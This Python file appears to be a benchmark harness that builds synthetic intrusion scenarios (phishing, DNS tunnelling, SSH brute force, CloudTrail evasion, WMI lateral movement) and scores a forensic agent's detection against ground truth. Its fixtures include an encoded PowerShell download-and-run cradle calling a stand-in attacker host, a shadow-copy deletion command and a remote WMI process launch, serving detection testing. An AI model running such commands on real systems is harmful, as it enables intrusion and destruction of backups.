from __future__ import annotations

import base64
import json
import os
import tempfile
import time
from dataclasses import dataclass
from typing import Any

from scapy.all import DNS, DNSQR, IP, Raw, TCP, UDP, wrpcap

from src.agent.nodes import parser_node
from src.eval.metrics import compute_causality_fidelity, compute_prf, extract_mitre_ids
from src.kb.retriever import get_mitre_mapping
from src.schema import ForensicArtifact

HUMAN_ANALYST_BASELINE_SECONDS = 2700.0  # 45 minutes per multi-domain Tier-2 incident


@dataclass
class BenchmarkScenario:
    name: str
    category: str
    ground_truth_iocs: set[str]
    ground_truth_ttps: set[str]
    expected_stages: list[list[str]]
    extra_artifacts: list[ForensicArtifact]


def _build_scenarios(tmpdir: str) -> list[tuple[BenchmarkScenario, list[str]]]:
    """Construct reproducible multi-domain benchmark scenarios in a temp directory."""
    scenarios: list[tuple[BenchmarkScenario, list[str]]] = []

    # ── Scenario 1: BOTS-Style Multi-Stage Phishing + DNS Tunnel + C2 + PowerShell ──
    eml_path = os.path.join(tmpdir, "bots_phish.eml")
    with open(eml_path, "w", encoding="utf-8") as f:
        f.write(
            "From: sec-alert@micros0ft-support.com\n"
            "To: alice@corp.local\n"
            "Subject: URGENT Password Expiry\n"
            "Date: Mon, 12 Oct 2026 09:00:00 +0000\n"
            "Authentication-Results: spf=fail dkim=fail\n"
            "Content-Type: text/plain\n\n"
            "Login here: http://evil-c2-server.com/login\n"
        )

    pcap_path = os.path.join(tmpdir, "bots_c2.pcap")
    base_ts = 1791795700.0
    pkts = []
    tunnel_dom = "dGhpc2lzYW1hbGljaW91c2V4ZmlsdHJhdGlvbnR1bm5lbHBheWxvYWQ.tunnel.attacker-network.org"
    p_dns = IP(src="192.168.1.50", dst="192.168.1.1") / UDP(sport=53000, dport=53) / DNS(rd=1, qd=DNSQR(qname=tunnel_dom))
    p_dns.time = base_ts + 10
    pkts.append(p_dns)
    for i in range(6):
        p_http = (
            IP(src="192.168.1.50", dst="10.10.10.50")
            / TCP(sport=49000 + i, dport=80, flags="PA")
            / Raw(load=f"GET /beacon/{i} HTTP/1.1\r\nHost: 10.10.10.50\r\n\r\n".encode())
        )
        p_http.time = base_ts + 20 + i * 5
        pkts.append(p_http)
    wrpcap(pcap_path, pkts)

    b64_ps = base64.b64encode(b"IEX (New-Object Net.WebClient).DownloadString('http://evil-c2-server.com/stage2')").decode("ascii")
    ps_art = ForensicArtifact(
        timestamp="2026-10-12T09:01:30Z",
        source_type="EVTX_4688",
        host="PC01.corp.local",
        user="alice",
        details=f"Process: cmd.exe | Cmdline: powershell -enc {b64_ps}",
        ioc_detected="http://evil-c2-server.com/login",
    )

    scenarios.append((
        BenchmarkScenario(
            name="BOTS-Style Phishing -> DNS Tunnel -> C2 Beacon -> Encoded PowerShell",
            category="Multi-Domain Intrusion",
            ground_truth_iocs={"http://evil-c2-server.com/login", tunnel_dom, "10.10.10.50"},
            ground_truth_ttps={"T1059.001", "T1071.004"},
            expected_stages=[
                ["eml_header", "eml_url"],
                ["evtx_4688", "powershell"],
                ["pcap_dns_tunnel", "pcap_c2_beacon"],
            ],
            extra_artifacts=[ps_art],
        ),
        [eml_path, pcap_path],
    ))

    # ── Scenario 2: Linux Server SSH Brute-Force + Sudo Reverse Shell ──
    auth_path = os.path.join(tmpdir, "auth.log")
    auth_lines = [
        f"Oct 12 10:00:0{i} db-01 sshd[900]: Failed password for root from 203.0.113.77 port 4412{i} ssh2"
        for i in range(6)
    ]
    auth_lines.append("Oct 12 10:01:00 db-01 sshd[901]: Accepted password for ops from 203.0.113.77 port 44129 ssh2")
    auth_lines.append("Oct 12 10:02:00 db-01 sudo: ops : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i")
    with open(auth_path, "w", encoding="utf-8") as f:
        f.write("\n".join(auth_lines))

    scenarios.append((
        BenchmarkScenario(
            name="Linux SSH Brute-Force & Sudo Interactive Shell Escalation",
            category="Linux Host Intrusion",
            ground_truth_iocs={"203.0.113.77", "/bin/bash"},
            ground_truth_ttps={"T1110", "T1548.003"},
            expected_stages=[
                ["linux_syslog_auth_fail"],
                ["linux_syslog_auth_success"],
                ["linux_syslog_sudo"],
                ["linux_ssh_bruteforce", "sigma_match"],
            ],
            extra_artifacts=[],
        ),
        [auth_path],
    ))

    # ── Scenario 3: AWS CloudTrail IAM AccessKey Persistence & Logging Evasion ──
    ct_path = os.path.join(tmpdir, "cloudtrail.json")
    with open(ct_path, "w", encoding="utf-8") as f:
        json.dump(
            {
                "Records": [
                    {
                        "eventTime": "2026-10-12T11:00:00Z",
                        "eventSource": "iam.amazonaws.com",
                        "eventName": "CreateAccessKey",
                        "awsRegion": "us-east-1",
                        "sourceIPAddress": "185.220.101.42",
                        "userIdentity": {"type": "IAMUser", "userName": "dev-ci"},
                    },
                    {
                        "eventTime": "2026-10-12T11:02:00Z",
                        "eventSource": "cloudtrail.amazonaws.com",
                        "eventName": "StopLogging",
                        "awsRegion": "us-east-1",
                        "sourceIPAddress": "185.220.101.42",
                        "userIdentity": {"type": "IAMUser", "userName": "dev-ci"},
                    },
                ]
            },
            f,
        )

    scenarios.append((
        BenchmarkScenario(
            name="AWS CloudTrail IAM Backdoor & Defense Evasion",
            category="Cloud Security",
            ground_truth_iocs={"185.220.101.42"},
            ground_truth_ttps={"T1098.001", "T1562.008"},
            expected_stages=[
                ["createaccesskey"],
                ["stoplogging"],
            ],
            extra_artifacts=[],
        ),
        [ct_path],
    ))

    # ── Scenario 4: EVTX Lateral Movement & Ransomware Precursor (WMI + VSS) ──
    wmi_art = ForensicArtifact(
        timestamp="2026-10-12T12:00:00Z",
        source_type="EVTX_4688",
        host="FIN-WS02",
        user="DOMAIN\\admin",
        details="Process: wmic.exe | Cmdline: wmic /node:10.0.0.25 process call create cmd.exe",
        ioc_detected="10.0.0.25",
    )
    vss_art = ForensicArtifact(
        timestamp="2026-10-12T12:02:00Z",
        source_type="EVTX_4688",
        host="FIN-WS02",
        user="SYSTEM",
        details="Process: vssadmin.exe | Cmdline: vssadmin delete shadows /all /quiet",
        ioc_detected=None,
    )

    scenarios.append((
        BenchmarkScenario(
            name="DARPA-Style WMI Lateral Movement & Shadow Copy Deletion",
            category="Lateral Movement & Impact",
            ground_truth_iocs={"10.0.0.25"},
            ground_truth_ttps={"T1047", "T1490"},
            expected_stages=[
                ["wmic /node:"],
                ["vssadmin delete shadows"],
            ],
            extra_artifacts=[wmi_art, vss_art],
        ),
        [],
    ))

    return scenarios


def _evaluate_scenario(scenario: BenchmarkScenario, file_paths: list[str], use_rag: bool = True) -> dict[str, Any]:
    t0 = time.perf_counter()

    state_out = parser_node({
        "file_paths": file_paths,
        "llm_model": "llama3.1",
        "artifacts": list(scenario.extra_artifacts),
    })
    artifacts = state_out["artifacts"]

    # Enrich suspicious artifacts with MITRE ChromaDB lookup if enabled
    rag_ttps: set[str] = set()
    if use_rag:
        for art in artifacts:
            if art.ioc_detected or art.source_type.startswith(("SIGMA_", "PCAP_DNS_TUNNEL", "CLOUD_")):
                matches = get_mitre_mapping(art.details, top_k=1)
                for m in matches:
                    if m.get("technique_id"):
                        rag_ttps.add(str(m["technique_id"]).upper())

    elapsed = round(time.perf_counter() - t0, 4)

    # IOC Metrics (evaluate against ground-truth malicious IOCs; exclude deterministic Sigma rule titles)
    extracted_iocs = {
        a.ioc_detected
        for a in artifacts
        if a.ioc_detected and a.source_type != "SIGMA_MATCH"
    }
    ioc_scores = compute_prf(extracted_iocs, scenario.ground_truth_iocs)

    # TTP Metrics (Sigma + optional RAG)
    sigma_ttps = extract_mitre_ids(artifacts, include_parent=False)
    combined_ttps = sigma_ttps | rag_ttps
    # Check both exact match and parent-technique alignment
    gt_expanded = set(scenario.ground_truth_ttps)
    pred_aligned = set()
    for gt in gt_expanded:
        parent = gt.split(".")[0]
        if gt in combined_ttps or parent in combined_ttps or any(p.startswith(parent) for p in combined_ttps):
            pred_aligned.add(gt)
    ttp_recall = round(len(pred_aligned) / len(gt_expanded), 4) if gt_expanded else 1.0
    ttp_scores = compute_prf(sigma_ttps, scenario.ground_truth_ttps)

    causality = compute_causality_fidelity(artifacts, scenario.expected_stages)
    speedup = round(HUMAN_ANALYST_BASELINE_SECONDS / max(elapsed, 0.001), 1)

    return {
        "scenario": scenario.name,
        "category": scenario.category,
        "artifacts_parsed": len(artifacts),
        "sigma_matches": sum(1 for a in artifacts if a.source_type == "SIGMA_MATCH"),
        "ioc_precision": ioc_scores["precision"],
        "ioc_recall": ioc_scores["recall"],
        "ioc_f1": ioc_scores["f1"],
        "sigma_ttp_precision": ttp_scores["precision"],
        "sigma_ttp_recall": ttp_scores["recall"],
        "hybrid_ttp_recall": ttp_recall,
        "causality_fidelity": causality,
        "latency_seconds": elapsed,
        "speedup_vs_human": speedup,
    }


def run_benchmark(use_rag: bool = True) -> dict[str, Any]:
    """Run all quantitative benchmark scenarios and return aggregate + per-scenario results."""
    with tempfile.TemporaryDirectory() as tmpdir:
        scenarios = _build_scenarios(tmpdir)
        results = [_evaluate_scenario(sc, fps, use_rag=use_rag) for sc, fps in scenarios]

    n = len(results)
    summary = {
        "scenarios_evaluated": n,
        "avg_ioc_precision": round(sum(r["ioc_precision"] for r in results) / n, 4),
        "avg_ioc_recall": round(sum(r["ioc_recall"] for r in results) / n, 4),
        "avg_ioc_f1": round(sum(r["ioc_f1"] for r in results) / n, 4),
        "avg_ttp_recall": round(sum(r["hybrid_ttp_recall"] for r in results) / n, 4),
        "avg_causality_fidelity": round(sum(r["causality_fidelity"] for r in results) / n, 4),
        "avg_latency_seconds": round(sum(r["latency_seconds"] for r in results) / n, 4),
        "human_baseline_seconds": HUMAN_ANALYST_BASELINE_SECONDS,
        "results": results,
    }
    return summary


if __name__ == "__main__":
    report = run_benchmark(use_rag=True)
    print(json.dumps(report, indent=2))
